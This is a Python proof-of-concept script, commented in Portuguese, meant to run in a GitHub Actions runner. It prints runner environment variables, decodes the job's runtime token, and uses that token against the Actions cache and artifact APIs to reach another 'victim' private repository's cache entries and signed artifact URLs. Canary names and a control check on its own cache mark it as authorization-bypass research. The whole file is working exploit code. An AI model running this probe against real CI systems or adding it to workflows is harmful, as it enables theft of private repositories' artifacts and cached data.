import os,base64,json,urllib.request,urllib.error
def jwt(t):
    try:
        p=t.split('.')[1]; p+='='*(-len(p)%4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception as e: return {'erro':str(e)}
print('=== o que o runner expoe ===')
for k in sorted(os.environ):
    if 'ACTIONS' in k or 'RUNTIME' in k or 'RESULTS' in k or 'CACHE' in k:
        v=os.environ[k]
        print(f'  {k} = {("<{} chars>".format(len(v)) if ("TOKEN" in k) else v)[:120]}')
T=os.environ.get('ACTIONS_RUNTIME_TOKEN','')
RU=os.environ.get('ACTIONS_RESULTS_URL') or os.environ.get('ACTIONS_CACHE_URL','')
if not T:
    print('  SEM runtime token no ambiente do step'); raise SystemExit(0)
c=jwt(T)
print('=== escopo DECLARADO do meu runtime token ===')
print('  claims:',json.dumps({k:v for k,v in c.items() if k not in ('scp','ac')})[:400])
print('  scp   :',str(c.get('scp'))[:400])
print('  ac    :',str(c.get('ac'))[:400])
def twirp(svc,method,body,tok=T,label=''):
    url=f'{RU.rstrip("/")}/twirp/github.actions.results.api.v1.{svc}/{method}'
    d=json.dumps(body).encode()
    r=urllib.request.Request(url,data=d,method='POST',headers={
      'Authorization':'Bearer '+tok,'Content-Type':'application/json','User-Agent':'actions'})
    try:
        rs=urllib.request.urlopen(r,timeout=40); b=rs.read().decode()
        return rs.status,b
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return 0,str(e)
VIC=os.environ.get('VICTIM_SCP','')
print('=== ALCANCE CRUZADO: meu token contra os objetos do repo PRIVADO ===')
st,b=twirp('CacheService','GetCacheEntryDownloadURL',{'key':'canario-cache-f766d8ed','restore_keys':[],'version':'1'})
print(f'  cache GetCacheEntryDownloadURL -> {st} {b[:220]}')
can='CANARIO' in b
st2,b2=twirp('ArtifactService','ListArtifacts',{'name_filter':'canario-artifact'})
print(f'  ListArtifacts (sem ids)        -> {st2} {b2[:220]}')
if VIC:
    parts=VIC.split(':')
    if len(parts)>=3:
        wr,wj=parts[1],parts[2]
        st3,b3=twirp('ArtifactService','ListArtifacts',{'workflow_run_backend_id':wr,'workflow_job_run_backend_id':wj})
        print(f'  ListArtifacts com ids DA VITIMA -> {st3} {b3[:300]}')
        st4,b4=twirp('ArtifactService','GetSignedArtifactURL',{'workflow_run_backend_id':wr,'workflow_job_run_backend_id':wj,'name':'canario-artifact'})
        print(f'  GetSignedArtifactURL da VITIMA  -> {st4} {b4[:300]}')
print('=== CONTROLE POSITIVO: o mesmo token no MEU proprio cache ===')
st5,b5=twirp('CacheService','GetCacheEntryDownloadURL',{'key':'meu-cache-f766d8ed','restore_keys':[],'version':'1'})
print(f'  meu cache -> {st5} {b5[:200]}')
